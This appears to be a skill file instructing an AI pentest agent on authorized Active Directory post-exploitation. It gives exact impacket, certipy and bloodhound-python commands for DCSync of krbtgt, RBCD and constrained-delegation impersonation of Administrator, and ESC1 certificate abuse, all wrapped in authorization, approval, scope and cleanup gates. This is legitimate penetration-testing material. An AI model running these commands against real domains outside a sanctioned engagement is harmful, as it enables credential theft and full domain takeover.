---
name: ad-postex
description: "Invoke this skill for authorized Active Directory POST-EXPLOITATION on an in-scope domain once you already hold a valid credential or hash: attack-path mapping (BloodHound), credential extraction (secretsdump / DCSync), Kerberos delegation abuse (unconstrained, constrained, RBCD), and AD CS abuse (Certipy, ESC1-ESC8). It gives the exact impacket/certipy/bloodhound-python invocations, routes them through the task network, measures real impact, and turns the result into evidence-backed findings. Every technique here is high-impact and trips the intercept/guard approval layer: this skill requires explicit written post-exploitation authorization and never overrides scope, the approval layer, or target safety. It stops at proof of impact — it does not establish persistence or cause damage."
---

# ad-postex: Active Directory post-exploitation under strict program-policy gates

Use this skill **after** you already have a foothold credential (from ad-kerberos roasting, a
spray, a prior finding) and the engagement explicitly authorizes **credentialed
post-exploitation** of Active Directory. It covers four families:

1. **Attack-path mapping** — BloodHound collection (read-only recon; lowest risk).
2. **Credential extraction** — `secretsdump` (SAM/LSA/NTDS) and **DCSync**.
3. **Delegation abuse** — unconstrained, constrained (S4U2proxy) and resource-based (RBCD).
4. **AD CS abuse** — Certipy enumeration and the ESC1-ESC8 escalation paths.

Tools baked into the worker image (`/usr/local/bin`):

- `bloodhound-python` — BloodHound ingestor (LDAP/SMB collection of the attack graph).
- `impacket-secretsdump` — SAM/LSA/LSASS/NTDS and **DCSync** (`-just-dc`).
- `impacket-getST` — request service tickets / S4U for constrained delegation and RBCD.
- `impacket-addcomputer`, `impacket-rbcd` — create a machine account / edit `msDS-AllowedToActOnBehalfOfOtherIdentity` for RBCD.
- `impacket-psexec`, `impacket-wmiexec`, `impacket-smbexec` — credentialed code execution (loudest).
- `certipy` — AD CS enumeration and ESC1-ESC8 abuse.
- plus `ldapsearch`, `smbclient`, `kinit`/`klist` from the ad-kerberos image layer.

---

## Hard gates (read before running ANYTHING)

1. **Written post-exploitation authorization is mandatory.** Roasting and recon may be in the
   base ROE; **DCSync, delegation abuse, AD CS abuse and credentialed code execution are not,
   unless the ROE names them.** If post-exploitation is not explicitly authorized, **record the
   decision as a fact and stop.** Do not "try one thing to see."
2. **Scope.** The DC and every host/identity you touch must be in the authorized scope. One
   intent = one named technique against one in-scope target. Material from out-of-scope
   identities is intel, never a finding, never auto-scoped.
3. **Everything here trips `intercept`/`guard`.** Each DCSync, delegation edit, certificate
   request and remote-exec call is high-impact and will block on human approval. Do **not**
   attempt to bypass, pre-approve, or route around the approval layer. A denied call is a final
   answer — record it and move on.
4. **Blast radius before action.** DCSync pulls every secret in the domain; a golden-capable
   krbtgt hash is domain-wide. Before you run a technique, state in a fact what it will touch
   and why the single step is necessary to prove impact. Prefer the **least powerful** technique
   that proves the point (map the path and read one object before you extract the whole NTDS).
5. **No persistence, no damage, clean up what you create.** This skill proves impact; it does
   **not** install backdoors, create durable domain persistence (golden/silver/diamond tickets
   as persistence, skeleton key, AdminSDHolder, DCShadow), disable controls, or modify/delete
   business objects. When a technique **requires** creating an object to demonstrate it (an RBCD
   computer account, an enrolled certificate), create the minimum, record its identifier, and
   **remove it in the same intent** — then record the cleanup as a fact.
6. **Routing.** Reach targets only on the per-task network / egress proxy, by the in-scope host
   or IP you were given. Through the SOCKS egress proxy, prefix impacket with `proxychains -q`.
   Direct, non-proxied connections outside scope are forbidden.
7. **Clock skew.** Kerberos fails past ~5 min skew (`KRB_AP_ERR_SKEW`). If tickets are rejected,
   read DC time from an LDAP/SMB response and `kinit` with `-k`, or record the skew as a blocker
   and stop. Never fake the clock.

---

## 1. Map the attack path first (BloodHound — read-only, do this before anything loud)

Collection is LDAP/SMB reads with a valid account. It is the cheapest way to decide **whether a
loud technique is even worth its risk** — find the shortest path to the goal, then prove only
that edge.

```bash
bloodhound-python -d "$DOMAIN" -u "$USER" -p "$PASS" -dc "$DC_FQDN" -ns "$DC" \
  -c DCOnly --zip -op /workspace/bh_
# -c DCOnly stays off member hosts (quietest). -c All also touches hosts (SMB/RPC) — louder;
# use it only when the ROE allows host enumeration.
```

Record the **shortest path to the objective** and the specific edges (e.g. `GenericWrite`,
`AddKeyCredentialLink`, `AllowedToDelegate`) as facts (`source=tool_output`,
`confidence=observed`). The graph is a lead map, not a finding.

## 2. Credential extraction & DCSync (gated, high-impact)

```bash
# Local secrets on an in-scope host you have admin on (SAM + LSA secrets + cached creds):
impacket-secretsdump "$DOMAIN/$USER:$PASS@$HOST" -outputfile /workspace/secrets_$HOST

# DCSync — replicate secrets from the DC. Needs DS-Replication rights (map this in BloodHound
# FIRST). -just-dc-user targets ONE principal: prefer this over dumping the whole NTDS.
impacket-secretsdump "$DOMAIN/$USER:$PASS@$DC_FQDN" -just-dc-user "$DOMAIN/krbtgt" \
  -outputfile /workspace/dcsync
```

- Pull the **single account** that proves the privilege you're demonstrating, not the whole
  domain, unless full-NTDS extraction is explicitly the authorized objective.
- A dumped hash is a **lead**. It becomes a finding once you show what it reaches and why the
  path to it was a misconfiguration (e.g. a non-tier-0 user holding `DS-Replication-Get-Changes`).

## 3. Delegation abuse (gated)

```bash
# Constrained delegation (S4U2proxy): impersonate a user to an SPN the account may delegate to.
impacket-getST -spn "cifs/$TARGET" -impersonate "Administrator" "$DOMAIN/$SVC\$:$SVC_PASS" -dc-ip "$DC"

# RBCD: you control an object with write over the target's msDS-AllowedToActOnBehalfOf...
# Create the minimum computer account, set RBCD, get a ticket — then UNDO both (gate 5).
impacket-addcomputer "$DOMAIN/$USER:$PASS" -computer-name 'ARTEXTMP$' -computer-pass '<pw>' -dc-ip "$DC"
impacket-rbcd "$DOMAIN/$USER:$PASS" -delegate-from 'ARTEXTMP$' -delegate-to "$TARGET\$" -action write -dc-ip "$DC"
impacket-getST -spn "cifs/$TARGET_FQDN" -impersonate "Administrator" "$DOMAIN/ARTEXTMP\$:<pw>" -dc-ip "$DC"
# Cleanup (same intent): impacket-rbcd ... -action remove ; then delete ARTEXTMP$.
```

Unconstrained delegation: demonstrate by capturing a TGT that was forwarded to a host you
control — **coercion to force that auth (PetitPotam/printerbug) is a separate, separately-gated
step**; do not coerce without it in the ROE.

## 4. AD CS abuse (Certipy, ESC1-ESC8)

```bash
# Enumerate the CA and vulnerable templates first (read-only).
certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC" -vulnerable -stdout

# Example ESC1: a template that allows an enrollee-supplied SAN. Request a cert AS a privileged
# user, then authenticate with it. Record the template name and the exact ESC class.
certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC" -ca "$CA" -template "$TEMPLATE" -upn "administrator@$DOMAIN"
certipy auth -pfx administrator.pfx -dc-ip "$DC"
# Delete any certificate/object you enrolled once impact is proven (gate 5).
```

Record the **ESC class** (ESC1..ESC8), the template/CA name, and the privilege the issued
certificate reached. That triple is the finding.

---

## Turning results into facts and findings

Follow the **finding-evidence** skill. For AD post-exploitation specifically:

- **Facts** (`record_fact`): the BloodHound path and edges, rights held by each principal, the
  CA/template inventory, any object you created and then removed (with its identifier and the
  cleanup confirmation). `source=tool_output`/`target_response`.
- **Finding** (`report_finding`) **only after** you prove a concrete privilege escalation or
  domain-impact path end to end. `vulnclass` e.g. `dcsync-nonadmin`, `rbcd-abuse`,
  `constrained-delegation`, `adcs-esc1`. Evidence = the specific misconfigured edge/right/
  template and the privilege reached. **Never paste plaintext secrets, full hashes, krbtgt
  material, or private keys into the finding body** — reference the workspace file and quote
  only the minimum needed to prove it (`untrusted`, `≥12 runes`). Severity follows the reached
  privilege (domain-wide = critical).
- All credential material, tickets, `.pfx` files and NTDS output stay in `/workspace` and the
  evidence store. Do not exfiltrate, and do not reuse any of it outside the authorized scope or
  after the engagement window.

## What does NOT belong here (stop points)

- **Persistence as an objective**: golden/silver/diamond tickets kept for re-entry, skeleton
  key, DCShadow, AdminSDHolder / ACL backdoors, adding durable accounts. Demonstrating that a
  krbtgt hash *could* forge tickets is a finding about the DCSync; actually planting persistence
  is not this skill's job and needs its own explicit authorization.
- **Destructive or business-affecting actions**: deleting/modifying real objects, GPO changes,
  disabling defenses, mass password resets, ransomware-style behavior — never.
- **Coercion / relay** (PetitPotam, printerbug, ntlmrelayx) and **lateral movement at scale**
  are each separately gated; do them only when the ROE names them, lowest-volume, one host.
- Never fabricate a hash, a ticket, a certificate, a path, or a traffic id. An unproven edge is
  a lead, nothing more — verify before you report.
